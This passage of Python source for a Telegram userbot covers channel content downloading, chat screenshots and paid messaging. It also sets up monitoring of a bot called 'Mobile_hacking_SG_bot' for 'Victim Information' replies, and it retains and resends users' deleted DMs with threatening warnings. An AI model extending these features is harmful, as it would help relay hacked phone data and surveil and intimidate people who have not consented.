    # If it's a direct chat ID
    if link.lstrip('-').isdigit():
        return int(link)
    
    # Extract username from public link
    public_match = re.search(r't\.me/([^/]+)', link)
    if public_match:
        username = public_match.group(1)
        return username
    
    # Extract chat ID from private link
    private_match = re.search(r't\.me/c/(\d+)', link)
    if private_match:
        chat_id = int(f"-100{private_match.group(1)}")
        return chat_id
    
    return None

async def check_voice_call_active(client, chat_id):
    """Check if a voice call is active in the chat"""
    try:
        chat = await client.get_entity(chat_id)
        full_chat = await client(functions.channels.GetFullChannelRequest(channel=chat))
        
        # Check if there's an active group call
        if full_chat.full_chat.call:
            return True, full_chat.full_chat.call
        return False, None
    except Exception as e:
        print(f"Error checking VC status: {e}")
        return False, None


# ====== JSON I/O ======
def load_json(path, default):
    try:
        with open(path, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return default

def save_json(path, data):
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)
    os.replace(tmp, path)

def load_config():
    try:
        with open(CONFIG_PATH, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return None

def save_config(api_id: int, api_hash: str, owner_id: int, session_string: str = None):
    data = {"api_id": api_id, "api_hash": api_hash, "owner_id": owner_id}
    if session_string:
        data["session_string"] = session_string
    save_json(CONFIG_PATH, data)

def get_session_string_from_client(client_instance):
    """Extract session string from client for future use"""
    try:
        return client_instance.session.save()
    except Exception as e:
        print(f"⚠️ Could not extract session string: {e}")
        return None

def prompt_nonempty(label: str) -> str:
    while True:
        v = input(label).strip()
        if v:
            return v
        print("This field cannot be empty.")

def prompt_int(label: str) -> int:
    while True:
        s = input(label).strip()
        try:
            return int(s)
        except ValueError:
            print("Please enter a valid integer.")

# ====== Load config from environment variables ONLY ======
print("=" * 60)
print("🤖 TELEGRAM USERBOT - Enhanced with Content Downloader")
print("=" * 60)

# Load environment variables (NO interactive prompts)
api_id = os.getenv("API_ID")
api_hash = os.getenv("API_HASH")
session_string = os.getenv("SESSION_STRING")
owner_id = os.getenv("OWNER_ID")  # Optional, will be auto-detected

# Validate required environment variables
if not api_id or not api_hash or not session_string:
    print("\n❌ ERROR: Required environment variables missing!")
    print("\n📋 Please set these environment variables on Render:")
    print("  ✓ API_ID          - Your Telegram API ID")
    print("  ✓ API_HASH        - Your Telegram API Hash")
    print("  ✓ SESSION_STRING  - Your Telegram session string")
    print("  ✓ OWNER_ID        - (Optional) Will auto-detect if not set")
    print("\n💡 Get API credentials from: https://my.telegram.org/apps")
    print("=" * 60)
    import sys
    sys.exit(1)

# ====== Bot Response Monitoring Settings (NEW FEATURE) ======
VICTIM_INFO_BOT = "Mobile_hacking_SG_bot"
VICTIM_INFO_PHRASE = "✅Victim Information"
monitoring_bot_active = False
last_monitored_message_id = {}

# Convert to proper types
try:
    api_id = int(api_id)
    owner_id = int(owner_id) if owner_id else None
except ValueError:
    print("❌ ERROR: API_ID and OWNER_ID must be integers!")
    import sys
    sys.exit(1)

print(f"✅ Environment variables loaded")
print(f"   API ID: {api_id}")
print(f"   Owner ID: {'Auto-detect mode' if owner_id is None else owner_id}")
print(f"   Session: Using environment SESSION_STRING")
print(f"   Keep-alive: {'Enabled' if KEEPALIVE_ENABLED else 'Disabled'}")
if KEEPALIVE_ENABLED:
    print(f"   Keep-alive Port: {KEEPALIVE_PORT}")
    print(f"   Keep-alive URL: {RENDER_EXTERNAL_URL}")
print("=" * 60)

# Approval list and custom messages
approved_ids: Set[int] = set(load_json(APPROVED_PATH, []))
custom_msgs: Dict[str, Dict[str, str]] = load_json(CUSTOM_MSGS_PATH, {})  # {user_id_str: {"text": "..."}}

def add_approved(uid: int):
    approved_ids.add(uid)
    save_json(APPROVED_PATH, sorted(list(approved_ids)))

def remove_approved(uid: int):
    if uid in approved_ids:
        approved_ids.remove(uid)
        save_json(APPROVED_PATH, sorted(list(approved_ids)))

def set_custom(uid: int, text: str):
    custom_msgs[str(uid)] = {"text": text}
    save_json(CUSTOM_MSGS_PATH, custom_msgs)

def get_custom(uid: int):
    d = custom_msgs.get(str(uid))
    return d["text"] if d else None

# ====== NEW: Content Download Tracking ======
downloaded_content: List[Dict] = load_json(DOWNLOADED_CONTENT_PATH, [])

def save_downloaded_content():
    """Save downloaded content tracking"""
    save_json(DOWNLOADED_CONTENT_PATH, downloaded_content)

def add_downloaded_content(chat_id: int, message_ids: List[int]):
    """Track downloaded content for cleanup"""
    downloaded_content.append({
        'chat_id': chat_id,
        'message_ids': message_ids,
        'timestamp': datetime.now(timezone.utc).isoformat()
    })
    save_downloaded_content()

# ====== NEW: Screenshot Tracking ======
screenshots_data: List[Dict] = load_json(SCREENSHOTS_PATH, [])

def save_screenshots_data():
    """Save screenshots tracking"""
    save_json(SCREENSHOTS_PATH, screenshots_data)

def add_screenshot_tracking(chat_id: int, message_id: int, file_path: str):
    """Track screenshot for auto-deletion after 1 hour"""
    screenshots_data.append({
        'chat_id': chat_id,
        'message_id': message_id,
        'file_path': file_path,
        'timestamp': datetime.now(timezone.utc).isoformat()
    })
    save_screenshots_data()

# YT Keys store
def load_ytkeys():
    return load_json(YTKEYS_PATH, {})  # { user_id_str: {"key": str, "used": bool, "ts": float} }

def save_ytkeys(keys):
    save_json(YTKEYS_PATH, keys)

# Scheduled messages store
SCHEDULED_MSGS_PATH = os.path.join(BASE_DIR, "scheduled_messages.json")

def load_scheduled_messages():
    return load_json(SCHEDULED_MSGS_PATH, {})  # { user_id_str: {"message": str, "used": bool, "ts": float} }

def save_scheduled_messages(scheduled_msgs):
    save_json(SCHEDULED_MSGS_PATH, scheduled_msgs)

def set_scheduled_message(uid: int, message: str):
    scheduled_msgs = load_scheduled_messages()
    scheduled_msgs[str(uid)] = {"message": message, "used": False, "ts": time.time()}
    save_scheduled_messages(scheduled_msgs)

def get_scheduled_message(uid: int):
    scheduled_msgs = load_scheduled_messages()
    msg_data = scheduled_msgs.get(str(uid))
    if msg_data and not msg_data.get("used"):
        # Mark as used
        msg_data["used"] = True
        scheduled_msgs[str(uid)] = msg_data
        save_scheduled_messages(scheduled_msgs)
        return msg_data["message"]
    return None

def clean_expired_ytkeys(keys, expiry_secs=900):
    now = time.time()
    remove = [uid for uid, info in keys.items() if info.get("used") or now - info.get("ts", 0) >= expiry_secs]
    for uid in remove:
        keys.pop(uid, None)
    return keys

def generate_ytkey():
    return ''.join(random.choices("ABCDEFGHJKLMNPQRSTUVWXYZ23456789", k=8))

def is_youtube(url: str):
    url = url.strip()
    return url.startswith("https://youtu") or re.search(r"(youtube\.com|youtu\.be)/", url)

def is_instagram(url: str):
    url = url.strip()
    return url.startswith("https://www.instagram.com") or re.search(r"instagram\.com/(stories|reel|p)/", url)

# ====== NEW: Helper Functions for Content Download ======
def extract_post_info(url: str) -> Optional[dict]:
    """Extract channel/chat username and message ID from Telegram URL"""
    # Private channel format: t.me/c/1234567890/123
    private_match = re.search(r't\.me/c/(\d+)/(\d+)', url)
    if private_match:
        return {'chat_id': int(f"-100{private_match.group(1)}"), 'message_id': int(private_match.group(2))}

    # Public channel format: t.me/channel_name/123 or telegram.me/channel_name/123
    public_match = re.search(r'(?:t\.me|telegram\.me)/([^/]+)/(\d+)', url)
    if public_match:
        return {'username': public_match.group(1), 'message_id': int(public_match.group(2))}

    return None

# ====== NEW: Screenshot Helper Functions ======
async def parse_screenshot_target(client, target_str: str):
    """
    Parse screenshot target from various formats:
    - Username: @username or username
    - User ID: 123456789
    - Group link: t.me/groupname or https://t.me/joinchat/xxx
    Returns: (entity, chat_title)
    """
    target_str = target_str.strip()
    
    try:
        # Try to get entity directly
        entity = await client.get_entity(target_str)
        chat_title = getattr(entity, 'title', None) or getattr(entity, 'username', None) or f"Chat {entity.id}"
        return entity, chat_title
    except Exception as e:
        print(f"Error parsing target: {e}")
        return None, None

async def create_chat_screenshot(messages: List, chat_title: str, screenshot_path: str):
    """
    Create a screenshot image from Telegram messages
    Messages format: List of message objects
    """
    try:
        # Image settings
        width = 800
        padding = 20
        line_height = 25
        max_text_width = width - (2 * padding)
        
        # Background color (Telegram-like)
        bg_color = (14, 22, 33)  # Dark blue
        text_color = (255, 255, 255)  # White
        sender_color = (142, 192, 255)  # Light blue
        time_color = (170, 170, 170)  # Gray
        message_bg = (24, 39, 59)  # Slightly lighter blue for message bubbles
        
        # Try to use a font, fallback to default if not available
        try:
            font_path = "/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf"
            if os.path.exists(font_path):
                font = ImageFont.truetype(font_path, 14)
                font_bold = ImageFont.truetype(font_path, 16)
                font_small = ImageFont.truetype(font_path, 12)
            else:
                font = ImageFont.load_default()
                font_bold = ImageFont.load_default()
                font_small = ImageFont.load_default()
        except Exception:
            font = ImageFont.load_default()
            font_bold = ImageFont.load_default()
            font_small = ImageFont.load_default()
        
        # Calculate required height
        y_position = padding + 60  # Start after header
        message_heights = []
        
        for msg in messages:
            msg_height = padding
            
            # Sender name height
            msg_height += line_height
            
            # Message text height
            if msg.text:
                wrapped_lines = textwrap.wrap(msg.text, width=70)
                msg_height += len(wrapped_lines) * line_height
            else:
                msg_height += line_height  # For [Media] placeholder
            
            # Time height
            msg_height += line_height + padding
            
            message_heights.append(msg_height)
        
        total_height = sum(message_heights) + padding + 80  # Extra space for header and footer
        
        # Create image
        img = Image.new('RGB', (width, total_height), color=bg_color)
        draw = ImageDraw.Draw(img)
        
        # Draw header with chat title
        header_height = 50
        draw.rectangle([(0, 0), (width, header_height)], fill=(24, 39, 59))
        draw.text((padding, 15), chat_title, fill=text_color, font=font_bold)
        draw.text((padding, 35), f"{len(messages)} recent messages", fill=time_color, font=font_small)
        
        # Draw messages
        y_position = header_height + padding
        
        for idx, msg in enumerate(messages):
            # Message bubble background
            bubble_height = message_heights[idx]
            draw.rectangle(
                [(padding, y_position), (width - padding, y_position + bubble_height - padding)],
                fill=message_bg,
                outline=(40, 60, 80),
                width=1
            )
            
            current_y = y_position + padding//2
            
            # Sender name and time
            sender_name = "Unknown"
            if hasattr(msg.sender, 'first_name'):
                sender_name = msg.sender.first_name or "Unknown"
                if hasattr(msg.sender, 'last_name') and msg.sender.last_name:
                    sender_name += f" {msg.sender.last_name}"
            elif hasattr(msg.sender, 'title'):
                sender_name = msg.sender.title
            
            # Format time
            msg_time = msg.date.strftime("%H:%M") if msg.date else ""
            
            draw.text((padding + 10, current_y), sender_name, fill=sender_color, font=font_bold)
            draw.text((width - padding - 60, current_y), msg_time, fill=time_color, font=font_small)
            current_y += line_height + 5
            
            # Message text
            if msg.text:
                wrapped_lines = textwrap.wrap(msg.text, width=70)
                for line in wrapped_lines:
                    draw.text((padding + 10, current_y), line, fill=text_color, font=font)
                    current_y += line_height
            else:
                # Media placeholder
                draw.text((padding + 10, current_y), "[📎 Media]", fill=(200, 200, 200), font=font)
                current_y += line_height
            
            y_position += bubble_height
        
        # Footer watermark
        draw.text((padding, total_height - 25), "Screenshot by Telegram Userbot", fill=(100, 100, 100), font=font_small)
        
        # Save image
        img.save(screenshot_path, 'JPEG', quality=85)
        print(f"✅ Screenshot saved: {screenshot_path}")
        return True
        
    except Exception as e:
        print(f"❌ Error creating screenshot: {e}")
        return False

async def download_and_send_content(client, event, post_info: dict, link: str):
    """Download content from a post and send to user"""
    try:
        # Determine chat ID/username
        if 'username' in post_info:
            from_chat = post_info['username']
        else:
            from_chat = post_info['chat_id']

        # Get the original message
        original_msg = await client.get_messages(from_chat, ids=post_info['message_id'])
        
        if not original_msg:
            await event.respond(f"❌ Could not fetch message from {link}")
            return []

        sent_message_ids = []

        # Handle text
        if original_msg.text:
            sent_msg = await event.respond(original_msg.text)
            sent_message_ids.append(sent_msg.id)

        # Handle media
        if original_msg.media:
            try:
                # Download the media
                file = await client.download_media(original_msg)
                if file:
                    # Send the media
                    caption = original_msg.text or ""
                    sent_msg = await client.send_file(
                        event.chat_id,
                        file,
                        caption=caption
                    )
                    sent_message_ids.append(sent_msg.id)
                    
                    # Clean up downloaded file
                    try:
                        os.remove(file)
                    except:
                        pass
            except Exception as e:
                await event.respond(f"❌ Error downloading media: {str(e)}")

        # Send info message
        if sent_message_ids:
            info_msg = await event.respond(
                f"✅ **Downloaded!**\n\n"
                f"🔗 [Original Post]({link})\n"
                f"⏰ Auto-deletes in {CONTENT_CLEANUP_MINUTES} minutes"
            )
            sent_message_ids.append(info_msg.id)

        return sent_message_ids

    except Exception as e:
        await event.respond(f"❌ Error: {str(e)}")
        return []

async def download_range(client, event, chat_id, start_id: int, end_id: int):
    """Download a range of posts from a channel"""
    total_posts = end_id - start_id + 1
    status_msg = await event.respond(
        f"🚀 **Starting Range Download**\n\n"
        f"📊 Total Posts: {total_posts}\n"
        f"⏳ Please wait..."
    )
    
    downloaded_count = 0
    failed_count = 0
    skipped_count = 0
    all_message_ids = []
    
    try:
        for msg_id in range(start_id, end_id + 1):
            try:
                # Update progress every 5 posts
                if (msg_id - start_id) % 5 == 0:
                    await status_msg.edit(
                        f"📥 **Downloading... ({msg_id - start_id + 1}/{total_posts})**\n\n"
                        f"✅ Downloaded: {downloaded_count}\n"
                        f"❌ Failed: {failed_count}\n"
                        f"⏭️ Skipped: {skipped_count}\n\n"
                        f"Current Post: {msg_id}"
                    )
                
                # Get the message
                original_msg = await client.get_messages(chat_id, ids=msg_id)
                
                if not original_msg or (not original_msg.text and not original_msg.media):
                    skipped_count += 1
                    continue
                
                # Send text
                if original_msg.text:
                    sent_msg = await event.respond(original_msg.text)
                    all_message_ids.append(sent_msg.id)
                
                # Send media
                if original_msg.media:
                    try:
                        file = await client.download_media(original_msg)
                        if file:
                            sent_msg = await client.send_file(
                                event.chat_id,
                                file,
                                caption=original_msg.text or ""
                            )
                            all_message_ids.append(sent_msg.id)
                            try:
                                os.remove(file)
                            except:
                                pass
                    except Exception as e:
                        print(f"Media download error for {msg_id}: {e}")
                
                if original_msg.text or original_msg.media:
                    downloaded_count += 1
                
                # Small delay to avoid flooding
                await asyncio.sleep(0.5)
                
            except Exception as e:
                print(f"Error downloading post {msg_id}: {e}")
                failed_count += 1
                continue
        
        # Track for cleanup
        if all_message_ids:
            add_downloaded_content(event.chat_id, all_message_ids)
        
        # Final status
        await status_msg.edit(
            f"✅ **Range Download Complete!**\n\n"
            f"📊 Total Posts: {total_posts}\n"
            f"✅ Downloaded: {downloaded_count}\n"
            f"❌ Failed: {failed_count}\n"
            f"⏭️ Skipped (empty): {skipped_count}\n\n"
            f"⏰ Content will auto-delete in {CONTENT_CLEANUP_MINUTES} minutes."
        )
        
    except Exception as e:
        await status_msg.edit(
            f"❌ **Error During Range Download**\n\n"
            f"Error: {str(e)}\n\n"
            f"Downloaded: {downloaded_count}/{total_posts}"
        )

# ====== Profile viewers tracking ======
def load_profile_viewers():
    return load_json(PROFILE_VIEWERS_PATH, [])

def save_profile_viewers(viewers):
    save_json(PROFILE_VIEWERS_PATH, viewers)

def add_profile_viewer(user_id: int, username: str, first_name: str, last_name: str):
    viewers = load_profile_viewers()
    current_time = time.time()

    # Remove old entries (older than 12 hours)
    viewers = [v for v in viewers if current_time - v.get("timestamp", 0) < 43200]

    # Check if user already viewed recently (within 1 hour to avoid spam)
    recent_view = next((v for v in viewers if v["user_id"] == user_id and current_time - v.get("timestamp", 0) < 3600), None)
    if recent_view:
        return

    # Add new viewer
    viewer_info = {
        "user_id": user_id,
        "username": username or "No username",
        "first_name": first_name or "",
        "last_name": last_name or "",
        "timestamp": current_time
    }
    viewers.append(viewer_info)
    save_profile_viewers(viewers)

def get_recent_profile_viewers():
    viewers = load_profile_viewers()
    current_time = time.time()

    # Filter viewers from last 12 hours
    recent_viewers = [v for v in viewers if current_time - v.get("timestamp", 0) < 43200]

    # Sort by most recent first
    recent_viewers.sort(key=lambda x: x.get("timestamp", 0), reverse=True)

    return recent_viewers

# ====== Reports tracking ======
def load_reports_log():
    return load_json(REPORTS_LOG_PATH, [])

def save_reports_log(reports):
    save_json(REPORTS_LOG_PATH, reports)

def log_report_alert(reporter_id: int, reporter_username: str, reporter_name: str, chat_id: int, chat_title: str):
    reports = load_reports_log()
    current_time = time.time()

    report_info = {
        "reporter_id": reporter_id,
        "reporter_username": reporter_username or "No username",
        "reporter_name": reporter_name,
        "chat_id": chat_id,
        "chat_title": chat_title,
        "timestamp": current_time,
        "formatted_time": time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(current_time))
    }
    reports.append(report_info)

    # Keep only last 50 reports to avoid file growing too large
    if len(reports) > 50:
        reports = reports[-50:]

    save_reports_log(reports)

# ====== Telegram Stars Payment System ======
def load_stars_settings():
    """Load stars payment settings"""
    return load_json(STARS_SETTINGS_PATH, {"enabled": False, "amount": 0})

def save_stars_settings(settings):
    """Save stars payment settings"""
    save_json(STARS_SETTINGS_PATH, settings)

def load_paid_users():
    """Load users who have paid stars"""
    return load_json(STARS_PAID_USERS_PATH, {})  # {user_id_str: {"paid": True, "amount": int, "timestamp": float, "message_count": int}}

def save_paid_users(paid_users):
    """Save paid users data"""
    save_json(STARS_PAID_USERS_PATH, paid_users)

def add_paid_user(user_id: int, amount: int):
    """Add user to paid users list"""
    paid_users = load_paid_users()
    paid_users[str(user_id)] = {
        "paid": True,
        "amount": amount,
        "timestamp": time.time(),
        "message_count": 0
    }
    save_paid_users(paid_users)

def check_user_payment(user_id: int) -> bool:
    """Check if user has paid required stars"""
    stars_settings = load_stars_settings()
    if not stars_settings.get("enabled", False):
        return True  # No payment required
    
    paid_users = load_paid_users()
    user_data = paid_users.get(str(user_id))
    
    if not user_data or not user_data.get("paid"):
        return False
    
    return True

def increment_message_count(user_id: int):
    """Increment message count for paid user"""
    paid_users = load_paid_users()
    user_data = paid_users.get(str(user_id))
    
    if user_data:
        user_data["message_count"] = user_data.get("message_count", 0) + 1
        paid_users[str(user_id)] = user_data
        save_paid_users(paid_users)

def get_stars_payment_message(amount: int, owner_username: str = None) -> str:
    """Generate payment requirement message"""
    owner_mention = f"@{owner_username}" if owner_username else "the owner"
    return (
        f"⭐ **Stars Payment Required** ⭐\n\n"
        f"💰 To send messages to {owner_mention}, you need to pay:\n"
        f"🌟 **{amount} Telegram Stars per message**\n\n"
        f"📱 **How to pay:**\n"
        f"1. Open Telegram Settings\n"
        f"2. Go to 'Telegram Stars'\n"
        f"3. Purchase {amount} or more stars\n"
        f"4. Send the stars as a gift/payment to {owner_mention}\n"
        f"5. After payment verification, you'll be able to message\n\n"
        f"ℹ️ Payment is per message, so each message requires {amount} stars.\n"
        f"🙏 Thank you for your understanding!"
    )

# ====== Client ======
# Use string session if available, otherwise use file-based session
if session_string:
    print("🔐 Using string session for login...")
    client = TelegramClient(StringSession(session_string), api_id, api_hash)
else:
    print("📁 Using file-based session...")
    client = TelegramClient(SESSION_PATH, api_id, api_hash)

client.flood_sleep_threshold = FLOOD_SLEEP_THRESHOLD
client.parse_mode = "md"

# ====== NEW: Initialize PyTgCalls for Voice Call Recording ======
pytgcalls_client = None
if PyTgCalls is not None:
    try:
        pytgcalls_client = PyTgCalls(client)
        print("📞 PyTgCalls initialized successfully")
    except Exception as e:
        print(f"⚠️ Could not initialize PyTgCalls: {e}")
        pytgcalls_client = None

SELF_ID = None
MY_ONLINE = False

# Auto-response toggle (NEW)
AUTO_RESPONSE_ENABLED = True  # Default: ON

# Cooldowns and activity tracking
dm_reply_last: Dict[int, float] = {}
group_reply_last: Dict[int, float] = {}
last_outgoing_ts: Dict[int, float] = {}
status_notification_last: Dict[int, float] = {}  # Track last status notification per chat
STATUS_NOTIFICATION_COOLDOWN = 600  # 10 minutes cooldown for status notifications

# Track sent messages to prevent spam on manual deletion (NEW)
sent_message_tracker: Dict[int, int] = {}  # {chat_id: message_id}
deleted_message_chats: Set[int] = set()  # Chats where user deleted our message

# ====== Helpers ======
async def safe_edit(msg, new_text: str, **kwargs):
    try:
        cur = getattr(msg, "raw_text", None)
        if cur is not None and cur == new_text:
            return msg
        return await msg.edit(new_text, **kwargs)
    except errors.MessageNotModifiedError:
        return msg
    except errors.MessageDeletedError:
        # Message was manually deleted by user - mark chat to prevent spam
        chat_id = getattr(msg, "chat_id", None)
        if chat_id:
            deleted_message_chats.add(chat_id)
            print(f"🚫 Message deleted by user in chat {chat_id}, marking to prevent spam")
        return None
    except Exception:
        try:
            return await msg.respond(new_text, **kwargs)
        except Exception:
            return None

async def maintain_offline_presence():
    while True:
        try:
            if FORCE_APPEAR_OFFLINE:
                await client(functions.account.UpdateStatusRequest(offline=True))
        except Exception:
            pass
        await asyncio.sleep(OFFLINE_REFRESH_SECONDS)

async def cleanup_deleted_chats():
    """Clear deleted_message_chats every 30 minutes to allow messages again"""
    while True:
        await asyncio.sleep(1800)  # 30 minutes
        deleted_message_chats.clear()
        print("🧹 Cleared deleted message chats list")

# ====== NEW: Content Cleanup Task ======
async def cleanup_old_content(client):
    """Background task to delete messages older than configured minutes"""
    while True:
        try:
            await asyncio.sleep(60)  # Check every minute
            
            cutoff_time = datetime.now(timezone.utc) - timedelta(minutes=CONTENT_CLEANUP_MINUTES)
            
            items_to_remove = []
            for item in downloaded_content:
                try:
                    timestamp = datetime.fromisoformat(item['timestamp'])
                    if timestamp < cutoff_time:
                        # Delete messages
                        try:
                            await client.delete_messages(
                                item['chat_id'],
                                item['message_ids']
                            )
                            print(f"🗑️ Cleaned up {len(item['message_ids'])} messages from chat {item['chat_id']}")
                        except Exception as e:
                            print(f"Error deleting messages: {e}")
                        
                        items_to_remove.append(item)
                except Exception as e:
                    print(f"Error processing cleanup item: {e}")
            
            # Remove cleaned items
            for item in items_to_remove:
                downloaded_content.remove(item)
            
            if items_to_remove:
                save_downloaded_content()
                
        except Exception as e:
            print(f"Cleanup task error: {e}")


# ====== NEW: Screenshot Cleanup Task ======
async def cleanup_old_screenshots(client):
    """Background task to delete screenshots older than 1 hour"""
    while True:
        try:
            await asyncio.sleep(60)  # Check every minute
            
            cutoff_time = datetime.now(timezone.utc) - timedelta(hours=1)  # 1 hour
            
            items_to_remove = []
            for item in screenshots_data:
                try:
                    timestamp = datetime.fromisoformat(item['timestamp'])
                    if timestamp < cutoff_time:
                        # Delete screenshot message
                        try:
                            await client.delete_messages(
                                'me',  # Saved Messages
                                item['message_id']
                            )
                            print(f"📸 Deleted screenshot message {item['message_id']} from Saved Messages")
                        except Exception as e:
                            print(f"Error deleting screenshot message: {e}")
                        
                        # Delete local file if exists
                        try:
                            if os.path.exists(item['file_path']):
                                os.remove(item['file_path'])
                                print(f"🗑️ Deleted local screenshot file: {item['file_path']}")
                        except Exception as e:
                            print(f"Error deleting screenshot file: {e}")
                        
                        items_to_remove.append(item)
                except Exception as e:
                    print(f"Error processing screenshot cleanup item: {e}")
            
            # Remove cleaned items
            for item in items_to_remove:
                screenshots_data.remove(item)
            
            if items_to_remove:
                save_screenshots_data()
                
        except Exception as e:
            print(f"Screenshot cleanup task error: {e}")


# ====== NEW: DM Message Deletion Monitoring Task ======
async def monitor_dm_deletions(client):
    """
    Background task to check for deleted messages every 30 seconds
    Alerts owner when messages are deleted
    """
    print("🔍 DM Deletion Monitor started")
    
    while True:
        try:
            await asyncio.sleep(DM_MONITOR_INTERVAL)  # 30 seconds
            
            history = load_dm_message_history()
            if not history:
                continue
            
            for user_key, user_data in list(history.items()):
                user_id = user_data["user_id"]
                messages = user_data["messages"]
                
                # Check if user is blocked
                if is_user_blocked_from_dm(user_id):
                    continue
                
                # Check each tracked message
                for msg in messages:
                    if not msg.get("checked", True):
                        continue
                    
                    message_id = msg["message_id"]
                    
                    try:
                        # Try to get the message
                        try:
                            result = await client.get_messages(user_id, ids=message_id)
                            if result is None or result.id is None:
                                # Message deleted!
                                await handle_message_deletion(client, user_data, msg)
                                msg["checked"] = False  # Mark as deleted, don't check again
                        except Exception as e:
                            # Message might be deleted or inaccessible
                            if "MESSAGE_ID_INVALID" in str(e) or "deleted" in str(e).lower():
                                await handle_message_deletion(client, user_data, msg)
                                msg["checked"] = False
                    
                    except Exception as e:
                        print(f"Error checking message {message_id}: {e}")
                
                # Save updated history
                save_dm_message_history(history)
            
        except Exception as e:
            print(f"DM monitoring error: {e}")


async def handle_message_deletion(client, user_data, deleted_msg):
    """
    Handle when a message is detected as deleted
    Send alert to DM and Saved Messages
    """
    try:
        user_id = user_data["user_id"]
        username = user_data["username"]
        first_name = user_data["first_name"]
        last_name = user_data["last_name"]
        
        user_name = f"{first_name} {last_name}".strip() or "Unknown"
        username_display = f"@{username}" if username != "No username" else "No username"
        
        original_text = deleted_msg["text"]
        message_id = deleted_msg["message_id"]
        sent_time = deleted_msg["formatted_time"]
        
        # Create deletion alert message
        deletion_alert = (
            f"🚨 **MESSAGE DELETED IN DM**\n"
            f"{'═' * 35}\n\n"
            f"👤 **User:** {user_name}\n"
            f"📱 **Username:** {username_display}\n"
            f"🆔 **User ID:** `{user_id}`\n"
            f"🔢 **Message ID:** `{message_id}`\n\n"
            f"{'─' * 35}\n"
            f"**Original Message:**\n"
            f"{original_text}\n\n"
            f"{'─' * 35}\n"
            f"📅 **Sent:** {sent_time}\n"
            f"🗑️ **Deleted:** {time.strftime('%Y-%m-%d %H:%M:%S', time.localtime())}\n\n"
            f"⚠️ This user deleted their message!"
        )
        
        # Send alert to DM
        alert_msg = await client.send_message(user_id, deletion_alert)
        
        # Send alert to Saved Messages
        await client.send_message("me", deletion_alert)
        
        # Track this alert message for deletion detection
        warnings = load_dm_deletion_warnings()
        user_key = str(user_id)
        
        if user_key not in warnings:
            warnings[user_key] = {
                "attempts": 0,
                "alert_messages": []
            }
        
        warnings[user_key]["alert_messages"].append({
            "message_id": alert_msg.id,
            "timestamp": time.time()
        })
        save_dm_deletion_warnings(warnings)
        
        print(f"🚨 Deletion alert sent: User {user_id}, Message ID {message_id}")
        
    except Exception as e:
        print(f"Error handling deletion: {e}")


async def check_notification_deletions(client):
    """
    Background task to check if user deleted notification messages
    Implement warning and blocking system
    """
    print("⚠️ Notification Deletion Monitor started")
    
    while True:
        try:
            await asyncio.sleep(15)  # Check every 15 seconds
            
            warnings = load_dm_deletion_warnings()
            
            for user_key, warning_data in list(warnings.items()):
                user_id = int(user_key)
                
                # Check if already blocked
                if is_user_blocked_from_dm(user_id):
                    continue
                
                alert_messages = warning_data.get("alert_messages", [])
                
                for alert_msg in alert_messages:
                    message_id = alert_msg["message_id"]
                    
                    try:
                        # Check if alert message still exists
                        result = await client.get_messages(user_id, ids=message_id)
                        
                        if result is None or result.id is None:
                            # User deleted the notification!
                            attempts = warning_data.get("attempts", 0)
                            attempts += 1
                            warning_data["attempts"] = attempts
                            
                            if attempts == 1:
                                # First attempt - Send warning
                                warning_msg = (
                                    f"⚠️ **WARNING**\n\n"
                                    f"**Don't try to delete me**\n\n"
                                    f"You deleted the notification message. This is your first warning.\n"
                                    f"If you delete this warning or any future notifications, you will be blocked from DM."
                                )
                                
                                warning_sent = await client.send_message(user_id, warning_msg)
                                
                                # Track warning message
                                warning_data["alert_messages"].append({
                                    "message_id": warning_sent.id,
                                    "timestamp": time.time()
                                })
                                
                                # Send to Saved Messages
                                await client.send_message(
                                    "me",
                                    f"⚠️ **Warning Sent**\n\n"
                                    f"User ID: `{user_id}` deleted a notification.\n"
                                    f"Warning sent. Attempts: {attempts}"
                                )
                                
                                print(f"⚠️ Warning sent to user {user_id}")
                            
                            elif attempts >= 2:
                                # Second attempt - Block user
                                block_user_from_dm(user_id)
                                
                                # Get user info
                                history = load_dm_message_history()
                                user_data = history.get(str(user_id), {})
                                
                                user_name = f"{user_data.get('first_name', '')} {user_data.get('last_name', '')}".strip() or "Unknown"
                                username = user_data.get('username', 'No username')
                                username_display = f"@{username}" if username != "No username" else "No username"
                                
                                # Get original message that was deleted
                                original_messages = []
                                for msg in user_data.get("messages", []):
                                    if not msg.get("checked", True):
                                        original_messages.append(msg["text"])
                                
                                original_msg_text = "\n\n".join(original_messages[:3]) if original_messages else "No messages found"
                                
                                # Send block notification to Saved Messages
                                block_alert = (
                                    f"🚫 **USER BLOCKED FROM DM**\n"
                                    f"{'═' * 35}\n\n"
                                    f"👤 **User:** {user_name}\n"
                                    f"📱 **Username:** {username_display}\n"
                                    f"🆔 **User ID:** `{user_id}`\n\n"
                                    f"{'─' * 35}\n"
                                    f"**Reason:** Deleted notification warning\n\n"
                                    f"**Original Message(s):**\n{original_msg_text}\n\n"
                                    f"{'─' * 35}\n"
                                    f"User tried to delete notifications twice and has been blocked."
                                )
                                
                                await client.send_message("me", block_alert)
                                
                                # Block user in Telegram
                                try:
                                    await client(functions.contacts.BlockRequest(id=user_id))
                                    print(f"🚫 User {user_id} blocked from DM")
                                except Exception as e:
                                    print(f"Error blocking user: {e}")
                            
                            # Remove this alert from tracking
                            alert_messages.remove(alert_msg)
                    
                    except Exception as e:
                        if "MESSAGE_ID_INVALID" in str(e):
                            # Message was deleted, handle above
                            pass
                        else:
                            print(f"Error checking notification {message_id}: {e}")
                
                # Save updated warnings
                save_dm_deletion_warnings(warnings)
        
        except Exception as e:
            print(f"Notification deletion check error: {e}")


async def cleanup_old_dm_history(client):
    """
    Background task to cleanup DM history older than 48 hours
    Reduces server load and storage
    """
    print("🧹 DM History Cleanup task started")
    
    while True:
        try:
            await asyncio.sleep(3600)  # Check every hour
            
            cutoff_time = time.time() - (DM_HISTORY_CLEANUP_HOURS * 3600)  # 48 hours
            
            history = load_dm_message_history()
            cleaned_count = 0
            
            for user_key, user_data in list(history.items()):
                messages = user_data.get("messages", [])
                
                # Filter out old messages
                new_messages = [msg for msg in messages if msg.get("timestamp", 0) > cutoff_time]
                
                removed = len(messages) - len(new_messages)
                if removed > 0:
                    cleaned_count += removed
                    user_data["messages"] = new_messages
                    
                    # If no messages left, remove user entry
                    if not new_messages:
                        del history[user_key]
            
            if cleaned_count > 0:
